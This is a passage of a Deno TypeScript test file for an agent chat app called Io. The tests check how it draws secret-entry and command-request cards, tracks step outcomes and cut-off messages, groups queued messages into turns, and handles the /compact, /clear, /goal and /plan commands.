  assert(scope({ host: "git.example.com", prefix: "/you/", auth: "basic", user: "you" }).includes('<code class="val">git.example.com/you/</code> as the password for <code class="val">you</code>'));
  assert(scope({}).includes("that command can read its value") && scope({ host: "a.example", auth: "bearer" }).includes("can’t read it unless the service sends it back"));
  // the person's own words close what is open, and start the next turn; the card stays where it was asked
  const said = await add(you(laptop), { type: "say", text: "later" });
  assertEquals([said.t.n, asking(w.chat).length, c.turns[0].items.map((i) => i.kind)], [1, 0, ["ask", "ask", "ask"]]);
  assert(cardOf(s.hash).includes("Secret not saved. You replied in chat.") && !cardOf(s.hash).includes("<input"));
  // one for commands: a box that takes several lines; kept, by the box's word, it says from which device
  const k = await add(lead, { type: "secret", name: "DEPLOY_KEY", purpose: "To sign" });
  assert(cardOf(k.hash).includes("<textarea") && !cardOf(k.hash).includes('type="password"'));
  const kept = await add({ kind: "box" }, { type: "kept", secret: k.hash, device: laptop.id });
  assertEquals([kept.t.n, asking(w.chat).length], [1, 0]);
  assert(cardOf(k.hash).includes("Saved on the computer running Io. Entered on another device") && !cardOf(k.hash).includes("<textarea"));
  // a stop of the question itself closes its card, and is no line of its own
  const q3 = await add(lead, { type: "question", questions: [{ text: "Sure?", options: [{ label: "Yes" }, { label: "No" }] }] });
  const stop = await add(you(laptop), { type: "stop", target: q3.hash });
  assertEquals([stop.t.n, stop.t.items.filter((i) => i.kind === "stop").length, w.chat.asks.get(q3.hash)!.end?.how], [1, 0, "stopped"]);
  assert(cardOf(q3.hash).includes("Closed without an answer."));
  // what does not fit is said in Io's own sentence
  assertEquals(explain(new Unfit("There is nothing to keep.")), "There is nothing to keep.");
});

Deno.test("an agent's work is read from the records: a step runs until its end is said and is then done, failed or stopped (or not known); a message that was cut off is marked; a turn's failure is a note in Io's words; a request stopped before it began is withdrawn and needs nobody; and all of it is the same after a reload", async () => {
  const w = await world(), laptop = await w.device("laptop"), logs = { roster: w.roster, chat: w.chat }, now = Date.now();
  const entries = [
    await w.chatLog(you(laptop), { type: "say", text: "build it" }),
    await w.chatLog(lead, { type: "activity", text: "Read plan.md" }), // (an older record, or a remark: no end is ever said of it)
    await w.chatLog(lead, { type: "step", text: "Ran npm test" }),
    await w.chatLog(lead, { type: "step", text: "Ran sleep 90" }),
    await w.chatLog(lead, { type: "step", text: "Wrote a.md", path: "/work/a.md" }),
  ];
  const c = Conversation.from(entries, w.chat), t = c.turns[0];
  const add = async (by: Author, body: Body) => c.add(await w.chatLog(by, body), w.chat);
  assertEquals(t.steps.map((s) => s.state), [undefined, "running", "running", "running"]);
  // each end is said of its own step, in the turn the step is in
  assertEquals((await add(lead, { type: "ended", of: entries[2].hash, how: "failed", note: "exit 1" })).n, 0);
  await add(lead, { type: "ended", of: entries[3].hash, how: "stopped" });
  await add({ kind: "agent", name: "lead/tests" }, { type: "ended", of: entries[4].hash, how: "failed" }); // (another agent's word about it: nothing)
  await add(lead, { type: "ended", of: entries[2].hash, how: "done" }); // (a second word about one that has ended: nothing)
  assertEquals(t.steps.map((s) => [s.state, s.note]), [[undefined, undefined], ["failed", "exit 1"], ["stopped", undefined], ["running", undefined]]);
  // the box lost sight of the last one: how it ended is not known, and it runs no more
  await add(lead, { type: "ended", of: entries[4].hash, how: "lost" });
  assertEquals([t.steps[3].state, t.steps[3].path], [undefined, "/work/a.md"]);
  assertEquals(summary(t.steps), "Read a file, changed a file, ran 2 commands, 1 failed, 1 stopped");
  // a message that was cut off is the message, marked; the mark is its agent's alone
  const half = await w.chatLog(lead, { type: "say", text: "It is runn" });
  c.add(half, w.chat);
  await add({ kind: "agent", name: "lead/tests" }, { type: "ended", of: half.hash, how: "stopped" });
  const said = t.items.find((i) => i.kind === "say")!;
  assertEquals(said.kind === "say" && said.line.cut, undefined);
  await add(lead, { type: "ended", of: half.hash, how: "stopped" });
  assertEquals(said.kind === "say" && [said.line.text, said.line.cut], ["It is runn", "stopped"]);
  // a turn that failed: a note where the answer would be, Io's sentence, and the short quote apart
  await add(lead, { type: "failed", text: "The model could not be reached, so this was not answered.", quote: "request failed (502)" });
  const note = t.items.at(-1)!;
  assertEquals(note.kind === "note" && [note.line.text, note.line.by, note.failed], ["The model could not be reached, so this was not answered.", lead, { quote: "request failed (502)" }]);
  // a request that is stopped before it began is withdrawn: no line beside it, nobody is needed, and no yes makes it run
  const asked = await w.chatLog(lead, { type: "request", command: "echo hi" }), req = w.chat.requests.get(asked.hash)!;
  c.add(asked, w.chat);
  assertEquals(c.pending(logs, now).length, 1);
  assertEquals((await add(you(laptop), { type: "stop", target: asked.hash })).n, 0);
  assertEquals(stateOf(req, logs, now), { kind: "unrun", why: "It was stopped before it began.", withdrawn: true });
  assertEquals([c.pending(logs, now).length, t.items.filter((i) => i.kind === "stop").length], [0, 0]);
  const drawn = card(req, stateOf(req, logs, now), { logs, now, confirmed: -1, live: true });
  assert(drawn.includes("Request withdrawn. The script was stopped before it began.") && drawn.includes("<b>Not run on the host computer</b>") && !drawn.includes('data-press="run"'), "a withdrawn request offers no Run, says why, and its heading is no question");
  // (a stop of one that runs is a line of its own, as before)
  const running = await w.chatLog(lead, { type: "request", command: "sleep 60" });
  c.add(running, w.chat);
  await w.state(laptop, { type: "decide", request: running.hash, run: true, at: now, time });
  c.add(await w.start(running.hash), w.chat);
  await add(you(laptop), { type: "stop", target: running.hash });
  assertEquals([stateOf(w.chat.requests.get(running.hash)!, logs, now).kind, t.items.filter((i) => i.kind === "stop").length], ["running", 1]);
  // read again from the start, as after a reload: the same, from the records alone
  const again = Conversation.from(w.entries.chat, w.chat).turns[0];
  assertEquals(again.steps.map((s) => [s.text, s.state, s.note]), t.steps.map((s) => [s.text, s.state, s.note]));
  assertEquals(again.items.map((i) => [i.kind, i.kind === "say" && i.line.cut, i.kind === "note" && i.failed]), t.items.map((i) => [i.kind, i.kind === "say" && i.line.cut, i.kind === "note" && i.failed]));
});

Deno.test("three messages before an answer: each answer is under its own message; a turn that held a note of the box's is owed nothing by the lead; and the files under Recent are those the person's files show", async () => {
  const w = await world(), laptop = await w.device("laptop"), me = you(laptop);
  const said = async (by: Author, body: Body) => await w.chatLog(by, body);
  const shape = (c: Conversation) => c.turns.map((t) => [t.you?.text ?? "", t.items.map((i) => i.kind === "say" || i.kind === "note" ? i.line.text : i.kind).join(",")]);
  const c = new Conversation(), add = async (by: Author, body: Body) => c.add(await said(by, body), w.chat);
  // (a harness that queues them answers each in its turn: the second answer is the second message's)
  for (const q of ["Q1", "Q2", "Q3"]) await add(me, { type: "say", text: q });
  for (const a of ["A1", "A2", "A3"]) await add(lead, { type: "say", text: a });
  const want = [["Q1", "A1"], ["Q2", "A2"], ["Q3", "A3"]];
  assertEquals(shape(c), want);
  assertEquals(shape(Conversation.from(w.entries.chat, w.chat)), want, "the same from the records alone");
  // a message that no agent was there to take: the box's note says so in its turn, and the lead owes that turn nothing
  await add(me, { type: "say", text: "hello from the device" });
  await add({ kind: "box" }, { type: "say", text: "No agent is connected right now; Io keeps trying." });
  await add(me, { type: "say", text: "Hello Cora" });
  await add(lead, { type: "say", text: "Hi, I'm Cora." });
  await add(me, { type: "say", text: "Please create the file" });
  await add(lead, { type: "say", text: "done" });
  const more = [["hello from the device", "No agent is connected right now; Io keeps trying."], ["Hello Cora", "Hi, I'm Cora."], ["Please create the file", "done"]];
  assertEquals(shape(c).slice(3), more);
  assertEquals(shape(Conversation.from(w.entries.chat, w.chat)).slice(3), more);
  // a file is under Recent only where the person's files can open it (/work, /shared): not one in an agent's own home
  const codex: Author = { kind: "agent", name: "codex" };
  await add(codex, { type: "activity", text: "Edited tokenizer.py", path: "/home/codex/parser/tokenizer.py" });
  await add(lead, { type: "activity", text: "Read plan.md", path: "/work/plan.md" });
  await add(codex, { type: "activity", text: "Wrote notes.txt", path: "/shared/p/notes.txt" });
  assertEquals(c.recent(), ["/shared/p/notes.txt", "/work/plan.md"]);
});

Deno.test("words of yours that come before the lead has answered wait for that answer: the work and the answer stay under the question they are for, then the new turn begins; a stop or a note of the box's ends the wait; and all of it is the same after a reload", async () => {
  const w = await world(), laptop = await w.device("laptop"), me = you(laptop);
  const said = async (by: Author, body: Body) => await w.chatLog(by, body);
  const shape = (c: Conversation) => c.turns.map((t) => [t.you?.text ?? "", t.steps.map((s) => s.text).join(","), t.items.map((i) => i.kind === "say" || i.kind === "note" || i.kind === "stop" ? i.line.text : i.kind).join(",")]);
  const c = new Conversation(), add = async (by: Author, body: Body) => c.add(await said(by, body), w.chat);
  await add(me, { type: "say", text: "tea?" });
  await add(me, { type: "say", text: "17 x 23?" }); // (sent while the lead was writing about tea)
  assertEquals(c.answering()?.n, 0, "the lead is still answering the first question");
  assertEquals((await add(lead, { type: "activity", text: "Read tea.md" })).n, 0);
  assertEquals((await add(lead, { type: "say", text: "Tea is old." })).n, 0, "the answer goes under the question it answers");
  assertEquals(c.answering()?.n, 1, "and the wait is over");
  await add(lead, { type: "say", text: "391" });
  await add(me, { type: "say", text: "thanks" }); // (answered already: a turn of its own at once)
  assertEquals(c.answering()?.n, 2);
  await add(lead, { type: "say", text: "You're welcome." });
  const want = [["tea?", "Read tea.md", "Tea is old."], ["17 x 23?", "", "391"], ["thanks", "", "You're welcome."]];
  assertEquals(shape(c), want);
  assertEquals(shape(Conversation.from(w.entries.chat, w.chat)), want, "the same from the records alone");
  // a stop ends the wait: what the lead was stopped from saying stays where it was said, what follows is under the newer words
  await add(me, { type: "say", text: "an essay" });
  await add(me, { type: "say", text: "and a poem" });
  await add(lead, { type: "say", text: "Half an ess" });
  await add(me, { type: "stop", target: "lead" });
  await add(lead, { type: "failed", text: "A message that was waiting was not read, because the agent was stopped." });
  // a note of the box's ends it too (the agent went away)
  await add(me, { type: "say", text: "again" });
  await add(me, { type: "say", text: "and again" });
  await add({ kind: "box" }, { type: "say", text: "The agent went away before it had answered your last 2 messages." });
  await add(lead, { type: "say", text: "Back." });
  const more = [["an essay", "", "Half an ess"], ["and a poem", "", "lead,A message that was waiting was not read, because the agent was stopped."], ["again", "", ""], [
    "and again",
    "",
    "The agent went away before it had answered your last 2 messages.,Back.",
  ]];
  assertEquals(shape(c).slice(3), more);
  assertEquals(shape(Conversation.from(w.entries.chat, w.chat)).slice(3), more);
  // words that come after a quarter of an hour in which the turn before heard nothing are a turn of their own
  const e1 = await said(me, { type: "say", text: "hello?" }), e2 = await said(me, { type: "say", text: "anyone?" }), e3 = await said(lead, { type: "say", text: "Yes." });
  const late = Conversation.from([e1, { ...e2, at: e1.at + 16 * MIN }, { ...e3, at: e1.at + 16 * MIN + 5 }], w.chat);
  assertEquals(shape(late), [["hello?", "", ""], ["anyone?", "", "Yes."]]);
});

Deno.test("the person's /compact and /clear are owed no answer: what is said next is a turn of its own; /clear lets go of what Cora was still answering, so her next answer is under the words after it; /goal is a message she answers", async () => {
  const w = await world(), laptop = await w.device("laptop"), me = you(laptop);
  const shape = (c: Conversation) => c.turns.map((t) => [t.you?.text ?? "", t.steps.map((s) => s.text).join(","), t.items.map((i) => i.kind === "say" ? i.line.text : i.kind).join(",")]);
  const c = new Conversation(), add = async (by: Author, body: Body) => c.add(await w.chatLog(by, body), w.chat);
  await add(me, { type: "say", text: "hello" });
  await add(lead, { type: "say", text: "Hi." });
  await add(me, { type: "say", text: "/compact" });
  await add(lead, { type: "step", text: "Summarized the conversation" });
  await add(me, { type: "say", text: "what next?" });
  assertEquals(c.answering()?.n, 2, "the words after /compact do not wait for an answer to it");
  await add(lead, { type: "say", text: "Your call." });
  // (an unanswered question, then /clear: what she was answering is let go, and the new words are hers to answer)
  await add(me, { type: "say", text: "a long essay, please" });
  await add(me, { type: "say", text: "/clear" });
  await add(lead, { type: "step", text: "Started fresh" });
  await add(me, { type: "say", text: "fresh start" });
  await add(lead, { type: "say", text: "Hello again." });
  await add(me, { type: "say", text: "/goal keep the build green" });
  await add(lead, { type: "activity", text: "Set the goal" });
  await add(lead, { type: "say", text: "On it." });
  // (a /goal that was not taken is owed nothing either: what is said next is a turn of its own)
  await add(me, { type: "say", text: "/goal and the docs" });
  const step = await w.chatLog(lead, { type: "step", text: "Set the goal" });
  c.add(step, w.chat);
  await add(lead, { type: "ended", of: step.hash, how: "failed", note: "A goal is already active." });
  await add(me, { type: "say", text: "ok, later" });
  await add(lead, { type: "say", text: "Sure." });
  // (/plan and /plan off are quiet toggles owed no answer; /plan <task> expects an answer unless failed)
  await add(me, { type: "say", text: "/plan" });
  await add(lead, { type: "step", text: "Entered plan mode" });
  await add(me, { type: "say", text: "/plan off" });
  await add(lead, { type: "step", text: "Left plan mode" });
  await add(me, { type: "say", text: "/plan map out rev5" });
  await add(lead, { type: "activity", text: "Entered plan mode" });
  await add(lead, { type: "say", text: "Here is the plan." });
  await add(me, { type: "say", text: "/plan nope" });
  const pfail = await w.chatLog(lead, { type: "step", text: "Entered plan mode" });
  c.add(pfail, w.chat);
  await add(lead, { type: "ended", of: pfail.hash, how: "failed", note: "Already planning." });
  await add(me, { type: "say", text: "fine" });
  await add(lead, { type: "say", text: "Ok." });
  const want = [["hello", "", "Hi."], ["/compact", "Summarized the conversation", ""], ["what next?", "", "Your call."], ["a long essay, please", "", ""], ["/clear", "Started fresh", ""], ["fresh start", "", "Hello again."], ["/goal keep the build green", "Set the goal", "On it."], ["/goal and the docs", "Set the goal", ""], ["ok, later", "", "Sure."], ["/plan", "Entered plan mode", ""], ["/plan off", "Left plan mode", ""], ["/plan map out rev5", "Entered plan mode", "Here is the plan."], ["/plan nope", "Entered plan mode", ""], ["fine", "", "Ok."]];
  assertEquals(shape(c), want);
  assertEquals(shape(Conversation.from(w.entries.chat, w.chat)), want, "the same from the records alone");
});
